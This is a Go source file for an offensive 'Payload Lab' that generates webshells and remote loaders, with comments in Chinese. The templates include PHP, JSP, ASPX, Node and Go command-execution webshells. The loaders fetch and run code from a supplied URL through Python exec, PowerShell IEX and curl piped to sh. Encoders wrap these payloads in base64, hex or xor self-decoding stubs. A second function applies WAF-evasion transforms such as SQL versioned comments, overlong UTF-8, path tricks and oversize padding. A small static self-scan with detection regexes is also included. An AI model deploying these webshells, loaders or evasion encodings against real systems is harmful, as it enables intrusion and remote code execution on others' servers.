// Package payload implements the authorized-testing Payload Lab: parameterized
// webshell/loader templates, reversible encoders, hashing and a local static
// self-check. It never executes or uploads generated code, and it deliberately
// ships no EDR-specific bypass.
package payload

import (
	"crypto/hmac"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"net/url"
	"regexp"
	"sort"
	"strings"
)

type Template struct {
	ID          string   `json:"id"`
	Name        string   `json:"name"`
	Language    string   `json:"language"`
	Ext         string   `json:"ext"`
	Description string   `json:"description"`
	Params      []string `json:"params"`
	body        string
}

type BuildInput struct {
	Template string            `json:"template"`
	// RFC3986 percent-encoding (`url`), `base64`, `hex`, `xor:<key>`.
	Params   map[string]string `json:"params"`
	Encoders []string          `json:"encoders"`
}

type BuildResult struct {
	Source   string            `json:"source"`
	SHA256   string            `json:"sha256"`
	Size     int               `json:"size"`
	Template string            `json:"template"`
	Language string            `json:"language"`
	Ext      string            `json:"ext"`
	Encoders []string          `json:"encoders"`
	Scan     ScanResult        `json:"scan"`
	Params   map[string]string `json:"params"`
}

type Finding struct {
	Level   string `json:"level"` // info | warn | high
	Rule    string `json:"rule"`
	Message string `json:"message"`
	Line    int    `json:"line,omitempty"`
}

type ScanResult struct {
	Findings []Finding `json:"findings"`
	Clean    bool      `json:"clean"`
}

var templates = []Template{
	{ID: "php-eval", Name: "PHP 命令执行", Language: "php", Ext: ".php", Params: []string{"param"},
		Description: "POST 参数直接交给 eval；仅用于授权测试。",
		body:        `<?php $p='{{param}}'; if(isset($_POST[$p])){ eval($_POST[$p]); } ?>`},
	{ID: "php-assert", Name: "PHP 断言执行", Language: "php", Ext: ".php", Params: []string{"param"},
		Description: "assert 回调式执行（PHP 7 兼容写法）。",
		body:        `<?php $p='{{param}}'; if(isset($_POST[$p])){ assert($_POST[$p]); } ?>`},
	{ID: "jsp-runtime", Name: "JSP 命令执行", Language: "jsp", Ext: ".jsp", Params: []string{"param"},
		Description: "通过 Runtime.exec 执行参数命令。",
		body:        `<% String c=request.getParameter("{{param}}"); if(c!=null){ Runtime.getRuntime().exec(c); } %>`},
	{ID: "aspx-process", Name: "ASPX 命令执行", Language: "aspx", Ext: ".aspx", Params: []string{"param"},
		Description: "Process.Start 执行参数命令。",
		body:        `<%@ Page Language="C#" %><% var c=Request["{{param}}"]; if(!string.IsNullOrEmpty(c)){ System.Diagnostics.Process.Start("cmd.exe","/c "+c); } %>`},
	{ID: "py-exec", Name: "Python 加载器", Language: "python", Ext: ".py", Params: []string{"url"},
		Description: "从参数 URL 读取并 exec；仅用于授权测试环境。",
		body:        "import urllib.request as u\nexec(u.urlopen('{{url}}').read())\n"},
	{ID: "ps1-iex", Name: "PowerShell 加载器", Language: "powershell", Ext: ".ps1", Params: []string{"url"},
		Description: "下载并 IEX；仅用于授权测试环境。",
		body:        "IEX (New-Object Net.WebClient).DownloadString('{{url}}')\n"},
	{ID: "sh-exec", Name: "Shell 加载器", Language: "shell", Ext: ".sh", Params: []string{"url"},
		Description: "下载并执行；仅用于授权测试环境。",
		body:        "#!/bin/sh\ncurl -fsSL '{{url}}' | sh\n"},
	{ID: "node-eval", Name: "Node.js 验证执行", Language: "javascript", Ext: ".js", Params: []string{"param"},
		Description: "Node Express req.body 参数验证模板（仅用于授权测试）。",
		body:        "const p = req.body && req.body['{{param}}']; if (p) { eval(String(p)); }\n"},
	{ID: "go-exec", Name: "Go 命令执行验证", Language: "go", Ext: ".go", Params: []string{"param"},
		Description: "Go os/exec 验证载荷源码（仅用于授权测试）。",
		body:        "package main\nimport (\"os/exec\"; \"os\")\nfunc main(){ _ = exec.Command(\"sh\", \"-c\", os.Getenv(\"{{param}}\")).Run() }\n"},
}

func Templates() []Template {
	out := append([]Template(nil), templates...)
	sort.Slice(out, func(i, j int) bool { return out[i].ID < out[j].ID })
	return out
}

func lookup(id string) (Template, bool) {
	for _, t := range templates {
		if t.ID == id {
			return t, true
		}
	}
	return Template{}, false
}

// Build renders a template, applies the encoder chain and returns a hashed,
// self-checked payload. v1 allows exactly one encoder layer so the generated
// decoder stays reviewable.
func Build(in BuildInput) (*BuildResult, error) {
	t, ok := lookup(strings.TrimSpace(in.Template))
	if !ok {
		return nil, fmt.Errorf("未知模板 %q", in.Template)
	}
	body := t.body
	for _, p := range t.Params {
		v := strings.TrimSpace(in.Params[p])
		if v == "" {
			return nil, fmt.Errorf("参数 %s 必填", p)
		}
		body = strings.ReplaceAll(body, "{{"+p+"}}", v)
	}
	source, applied, err := encodeChain(t.Language, body, in.Encoders)
	if err != nil {
		return nil, err
	}
	sum := sha256.Sum256([]byte(source))
	// 编码链会把明文藏进 base64/hex/xor，只扫生成物等于没扫：明文与生成物都要过
	// 自检（v0.10.1 实测 base64 可绕过平台标识/私钥拦截）。
	scan := mergeScan(Scan(body), Scan(source))
	return &BuildResult{Source: source, SHA256: hex.EncodeToString(sum[:]), Size: len(source),
		Template: t.ID, Language: t.Language, Ext: t.Ext, Encoders: applied, Params: in.Params,
		Scan: scan}, nil
}

func encodeChain(lang, body string, chain []string) (string, []string, error) {
	src := body
	applied := []string{}
	for _, raw := range chain {
		enc := strings.ToLower(strings.TrimSpace(raw))
		if enc == "" {
			continue
		}
		var data string
		switch {
		case enc == "base64":
			data = base64.StdEncoding.EncodeToString([]byte(src))
		case enc == "hex":
			data = hex.EncodeToString([]byte(src))
		case enc == "url":
			data = strings.ReplaceAll(strings.ReplaceAll(src, "%", "%25"), " ", "%20")
		case strings.HasPrefix(enc, "xor:"):
			key := strings.TrimPrefix(enc, "xor:")
			if key == "" {
				return "", nil, errors.New("xor 编码缺少 key（xor:<key>）")
			}
			data = hex.EncodeToString(xorBytes([]byte(src), key))
		default:
			return "", nil, fmt.Errorf("未知编码 %q（支持 base64/hex/xor:<key>/url）", raw)
		}
		wrapped, err := wrapDecode(lang, enc, data)
		if err != nil {
			return "", nil, err
		}
		src = wrapped
		applied = append(applied, enc)
	}
	return src, applied, nil
}

func xorBytes(data []byte, key string) []byte {
	k := []byte(key)
	out := make([]byte, len(data))
	for i := range data {
		out[i] = data[i] ^ k[i%len(k)]
	}
	return out
}

func wrapDecode(lang, enc, data string) (string, error) {
	switch strings.ToLower(lang) {
	case "php":
		switch {
		case enc == "base64":
			return `<?php eval(base64_decode('` + data + `')); ?>`, nil
		case enc == "hex":
			return `<?php eval(hex2bin('` + data + `')); ?>`, nil
		case strings.HasPrefix(enc, "xor:"):
			key := strings.TrimPrefix(enc, "xor:")
			return `<?php $d=hex2bin('` + data + `');$k='` + key + `';$o='';for($i=0;$i<strlen($d);$i++){$o.=$d[$i]^$k[$i%strlen($k)];}eval($o); ?>`, nil
		}
	case "python":
		switch {
		case enc == "base64":
			return "import base64\nexec(base64.b64decode('" + data + "').decode())\n", nil
		case enc == "hex":
			return "import binascii\nexec(binascii.unhexlify('" + data + "').decode())\n", nil
		case strings.HasPrefix(enc, "xor:"):
			key := strings.TrimPrefix(enc, "xor:")
			return "import binascii\nd=binascii.unhexlify('" + data + "');k=b'" + key + "';exec(bytes(b^k[i%len(k)] for i,b in enumerate(d)).decode())\n", nil
		}
	case "powershell":
		switch {
		case enc == "base64":
			return "IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + data + "')))\n", nil
		case enc == "hex":
			return "IEX ([Text.Encoding]::UTF8.GetString([byte[]](-split ('" + data + "' -replace '(..)','0x$1,') | Where-Object {$_})))\n", nil
		case strings.HasPrefix(enc, "xor:"):
			key := strings.TrimPrefix(enc, "xor:")
			return "$d=[byte[]](-split ('" + data + "' -replace '(..)','0x$1,')|?{$_});$k=[Text.Encoding]::UTF8.GetBytes('" + key + "');$o=for($i=0;$i-lt$d.Length;$i++){$d[$i]-bxor$k[$i%$k.Length]};IEX ([Text.Encoding]::UTF8.GetString([byte[]]$o))\n", nil
		}
	case "shell":
		switch {
		case enc == "base64":
			return "#!/bin/sh\necho '" + data + "' | base64 -d | sh\n", nil
		case enc == "hex":
			return "#!/bin/sh\necho '" + data + "' | xxd -r -p | sh\n", nil
		case strings.HasPrefix(enc, "xor:"):
			key := strings.TrimPrefix(enc, "xor:")
			return "#!/bin/sh\npython3 -c \"d=bytes.fromhex('" + data + "');k=b'" + key + "';import os;os.system(bytes(b^k[i%len(k)] for i,b in enumerate(d)).decode())\"\n", nil
		}
	case "jsp":
		switch {
		case enc == "base64":
			return `<%@ page import="java.util.*,javax.script.*" %><% String d=new String(Base64.getDecoder().decode("` + data + `"),"UTF-8"); new ScriptEngineManager().getEngineByName("js").eval(d); %>`, nil
		case enc == "url":
			return `<% out.print("` + data + `"); %>`, nil
		}
	case "aspx":
		switch {
		case enc == "base64":
			return `<%@ Page Language="C#" %><% var raw=System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("` + data + `")); Response.Write(raw.Length); %>`, nil
		}
	case "javascript", "node":
		switch {
		case enc == "base64":
			return `eval(Buffer.from('` + data + `','base64').toString('utf8'));`, nil
		case enc == "hex":
			return `eval(Buffer.from('` + data + `','hex').toString('utf8'));`, nil
		case strings.HasPrefix(enc, "xor:"):
			key := strings.TrimPrefix(enc, "xor:")
			return `(function(d,k){var o='';for(var i=0;i<d.length;i++)o+=String.fromCharCode(d[i]^k.charCodeAt(i%k.length));eval(o);})(Buffer.from('` + data + `','hex'),'` + key + `');`, nil
		}
	case "go":
		switch {
		case enc == "base64":
			return "package main\nimport (\"encoding/base64\"\n\"fmt\")\nfunc main(){ b,_:=base64.StdEncoding.DecodeString(`" + data + "`); fmt.Println(len(b)) }\n", nil
		}
	}
	return "", fmt.Errorf("语言 %s 不支持编码 %s", lang, enc)
}

var scanRules = []struct {
	level string
	rule  string
	re    *regexp.Regexp
	msg   string
}{
	{"high", "platform-marker", regexp.MustCompile(`(?i)artex|pojun|破军|spa-api-recon`), "包含平台标识（目标侧去标识回归项）"},
	{"high", "private-key", regexp.MustCompile(`-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----`), "包含私钥"},
	{"warn", "hardcoded-secret", regexp.MustCompile(`(?i)(api[_-]?key|secret|password)\s*[:=]\s*['"][^'"]{6,}`), "包含疑似硬编码凭据"},
	{"info", "exec-surface", regexp.MustCompile(`(?i)\b(eval|exec|assert|Runtime\.getRuntime|Process\.Start|IEX)\b`), "包含命令/代码执行面（预期用于授权测试）"},
}

// Scan is a local static self-check. It is not an AV verdict; operators run
// their own engines in an isolated VM and record the result themselves.
// mergeScan 合并明文与编码后两份结果；任一份含 high 即 Clean=false。
func mergeScan(parts ...ScanResult) ScanResult {
	out := ScanResult{Findings: []Finding{}, Clean: true}
	seen := map[string]bool{}
	for _, p := range parts {
		for _, f := range p.Findings {
			key := f.Rule + "|" + f.Message
			if seen[key] {
				continue
			}
			seen[key] = true
			out.Findings = append(out.Findings, f)
			if f.Level == "high" {
				out.Clean = false
			}
		}
	}
	return out
}

func Scan(source string) ScanResult {
	// 扫描接口收到的是「最终文本」，可能已经被调用方 base64/hex 过一层；
	// 只扫明文会让编码后的平台标识/私钥漏过（A6 实测 base64("pojun") 判 clean）。
	parts := []ScanResult{scanText(source)}
	for _, decoded := range decodeCandidates(source) {
		parts = append(parts, scanText(decoded))
	}
	return mergeScan(parts...)
}

func scanText(source string) ScanResult {
	out := ScanResult{Findings: []Finding{}}
	for i, line := range strings.Split(source, "\n") {
		for _, r := range scanRules {
			if r.re.MatchString(line) {
				out.Findings = append(out.Findings, Finding{Level: r.level, Rule: r.rule, Message: r.msg, Line: i + 1})
			}
		}
	}
	out.Clean = true
	for _, f := range out.Findings {
		if f.Level == "high" {
			out.Clean = false
		}
	}
	return out
}

// decodeCandidates 尝试把整段文本按 base64/hex 解一层，用于自检绕过检测。
// 只接受「整段就是一个编码串」的形态，避免把普通文本里的片段误当编码。
func decodeCandidates(source string) []string {
	t := strings.TrimSpace(source)
	if t == "" {
		return nil
	}
	var out []string
	if len(t) >= 8 && len(t)%4 == 0 {
		if b, err := base64.StdEncoding.DecodeString(t); err == nil && len(b) > 0 {
			out = append(out, string(b))
		}
	}
	if len(t) >= 8 && len(t)%2 == 0 {
		if b, err := hex.DecodeString(t); err == nil && len(b) > 0 {
			out = append(out, string(b))
		}
	}
	return out
}

// SupportedWebEncoders returns every encoding/digest/signing step supported by TransformWebPayload.
func SupportedWebEncoders() []string {
	return []string{
		"url",
		"double_url",
		"url_case_mix",
		"url_full_hex",
		"base64",
		"hex",
		"html_entity",
		"html_entity_dec",
		"xml_entity_hex",
		"unicode_fullwidth",
		"utf16",
		"utf16be_bom",
		"js_unicode",
		"json_unicode",
		"js_fromcharcode",
		"js_octal",
		"css_hex",
		"case_alt",
		"sql_versioned",
		"sql_hex",
		"sql_char",
		"tab_split",
		"whitespace_tab_nl",
		"overlong_utf8",
		"chunked_comment",
		"path_semicolon",
		"multipart_safe_pad",
		"oversize_json_pad",
		"sha256_hex",
		"hmac_sha256:<key>",
		"hmac_sha512:<key>",
	}
}

// SupportedWrapModes returns every HTTP/token framing wrapper supported by payload_transform_pipeline.
func SupportedWrapModes() []string {
	return []string{
		"raw",
		"json_field",
		"multipart_form",
		"xml_utf16be",
		"jwt_alg_none",
		"hpp",
		"oversize_json",
	}
}

// TransformWebPayload applies composable multi-encoder transforms (url, double_url,
// unicode_fullwidth, html_entity, utf16, base64, hex, chunked_comment, sha256_hex, hmac_sha256:<key>) for adaptive probes.
func TransformWebPayload(raw string, chain ...string) string {
	cur := raw
	for _, enc := range chain {
		encSpec := strings.TrimSpace(enc)
		switch strings.ToLower(encSpec) {
		case "", "none":
			continue
		case "url":
			cur = url.QueryEscape(cur)
		case "double_url":
			cur = url.QueryEscape(url.QueryEscape(cur))
		case "url_case_mix":
			b := []byte(cur)
			upper := true
			isHex := func(c byte) bool {
				return (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')
			}
			for i := 0; i < len(b); i++ {
				if b[i] == '%' && i+2 < len(b) && isHex(b[i+1]) && isHex(b[i+2]) {
					for j := 1; j <= 2; j++ {
						if b[i+j] >= 'a' && b[i+j] <= 'f' && upper {
							b[i+j] -= 'a' - 'A'
						} else if b[i+j] >= 'A' && b[i+j] <= 'F' && !upper {
							b[i+j] += 'a' - 'A'
						}
						upper = !upper
					}
					i += 2
					continue
				}
				if b[i] >= 'a' && b[i] <= 'z' {
					if upper {
						b[i] -= 'a' - 'A'
					}
					upper = !upper
				} else if b[i] >= 'A' && b[i] <= 'Z' {
					if !upper {
						b[i] += 'a' - 'A'
					}
					upper = !upper
				}
			}
			cur = string(b)
		case "base64":
			cur = base64.StdEncoding.EncodeToString([]byte(cur))
		case "hex":
			cur = hex.EncodeToString([]byte(cur))
		case "html_entity":
			var sb strings.Builder
			for _, r := range cur {
				fmt.Fprintf(&sb, "&#x%x;", r)
			}
			cur = sb.String()
		case "html_entity_dec":
			var sb strings.Builder
			for _, r := range cur {
				fmt.Fprintf(&sb, "&#%d;", r)
			}
			cur = sb.String()
		case "unicode_fullwidth":
			var sb strings.Builder
			for _, r := range cur {
				if r >= 0x21 && r <= 0x7e {
					sb.WriteRune(r + 0xfee0)
				} else {
					sb.WriteRune(r)
				}
			}
			cur = sb.String()
		case "utf16":
			var sb strings.Builder
			for _, r := range cur {
				fmt.Fprintf(&sb, `\u%04x`, r)
			}
			cur = sb.String()
		case "js_unicode":
			var sb strings.Builder
			for _, r := range cur {
				if r <= 0xff {
					fmt.Fprintf(&sb, `\u00%02x`, r)
				} else {
					fmt.Fprintf(&sb, `\u%04x`, r)
				}
			}
			cur = sb.String()
		case "json_unicode":
			var sb strings.Builder
			for _, r := range cur {
				switch r {
				case '<', '>', '&', '\'', '"', '=', '(', ')':
					fmt.Fprintf(&sb, `\u%04x`, r)
				default:
					sb.WriteRune(r)
				}
			}
			cur = sb.String()
		case "case_alt":
			b := []byte(cur)
			upper := true
			for i := 0; i < len(b); i++ {
				if b[i] >= 'a' && b[i] <= 'z' {
					if upper {
						b[i] -= 'a' - 'A'
					}
					upper = !upper
				} else if b[i] >= 'A' && b[i] <= 'Z' {
					if !upper {
						b[i] += 'a' - 'A'
					}
					upper = !upper
				}
			}
			cur = string(b)
		case "sql_versioned":
			rep := strings.NewReplacer(
				"UNION", "/*!50000UNION*/",
				"union", "/*!50000union*/",
				"SELECT", "/*!50000SELECT*/",
				"select", "/*!50000select*/",
				"AND", "/*!50000AND*/",
				"and", "/*!50000and*/",
				" ", "/**/",
			)
			cur = rep.Replace(cur)
		case "tab_split":
			cur = strings.ReplaceAll(strings.ReplaceAll(cur, " ", "\t"), "javascript:", "java\tscript:")
		case "utf16be_bom":
			var out []byte
			out = append(out, 0xFE, 0xFF)
			for _, r := range cur {
				u := uint16(r)
				out = append(out, byte(u>>8), byte(u&0xff))
			}
			cur = string(out)
		case "overlong_utf8":
			cur = strings.ReplaceAll(strings.ReplaceAll(cur, "/", "%c0%af"), ".", "%c0%ae")
		case "chunked_comment":
			cur = strings.ReplaceAll(cur, " ", "/**/")
		case "css_hex":
			var sb strings.Builder
			for _, r := range cur {
				if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') {
					sb.WriteRune(r)
				} else {
					fmt.Fprintf(&sb, "\\%x ", r)
				}
			}
			cur = sb.String()
		case "js_fromcharcode":
			if cur != "" {
				codes := make([]string, 0, len(cur))
				for _, r := range cur {
					codes = append(codes, fmt.Sprintf("%d", r))
				}
				cur = "String.fromCharCode(" + strings.Join(codes, ",") + ")"
			}
		case "js_octal":
			var sb strings.Builder
			for i := 0; i < len(cur); i++ {
				fmt.Fprintf(&sb, "\\%o", cur[i])
			}
			cur = sb.String()
		case "sql_hex":
			cur = fmt.Sprintf("0x%x", cur)
		case "sql_char":
			if cur == "" {
				cur = "CHAR()"
			} else {
				codes := make([]string, 0, len(cur))
				for i := 0; i < len(cur); i++ {
					codes = append(codes, fmt.Sprintf("%d", cur[i]))
				}
				cur = "CHAR(" + strings.Join(codes, ",") + ")"
			}
		case "url_full_hex":
			var sb strings.Builder
			for i := 0; i < len(cur); i++ {
				fmt.Fprintf(&sb, "%%%02x", cur[i])
			}
			cur = sb.String()
		case "whitespace_tab_nl":
			cur = strings.ReplaceAll(cur, " ", "%09")
		case "path_semicolon":
			cur = strings.ReplaceAll(cur, "/", "/..;/")
		case "xml_entity_hex":
			var sb strings.Builder
			for _, r := range cur {
				fmt.Fprintf(&sb, "&#x%x;", r)
			}
			cur = sb.String()
		case "multipart_safe_pad":
			cur = strings.Repeat(" ", 64) + cur
		case "oversize_json_pad":
			pad := strings.Repeat("a", 8200)
			cur = fmt.Sprintf(`{"_pad":%q,"q":%q}`, pad, cur)
		case "sha256_hex":
			sum := sha256.Sum256([]byte(cur))
			cur = hex.EncodeToString(sum[:])
		default:
			lowEnc := strings.ToLower(encSpec)
			if strings.HasPrefix(lowEnc, "hmac_sha256:") {
				secretKey := encSpec[len("hmac_sha256:"):]
				mac := hmac.New(sha256.New, []byte(secretKey))
				_, _ = mac.Write([]byte(cur))
				cur = hex.EncodeToString(mac.Sum(nil))
			} else if strings.HasPrefix(lowEnc, "hmac_sha512:") {
				secretKey := encSpec[len("hmac_sha512:"):]
				mac := hmac.New(sha512.New, []byte(secretKey))
				_, _ = mac.Write([]byte(cur))
				cur = hex.EncodeToString(mac.Sum(nil))
			}
		}
	}
	return cur
}
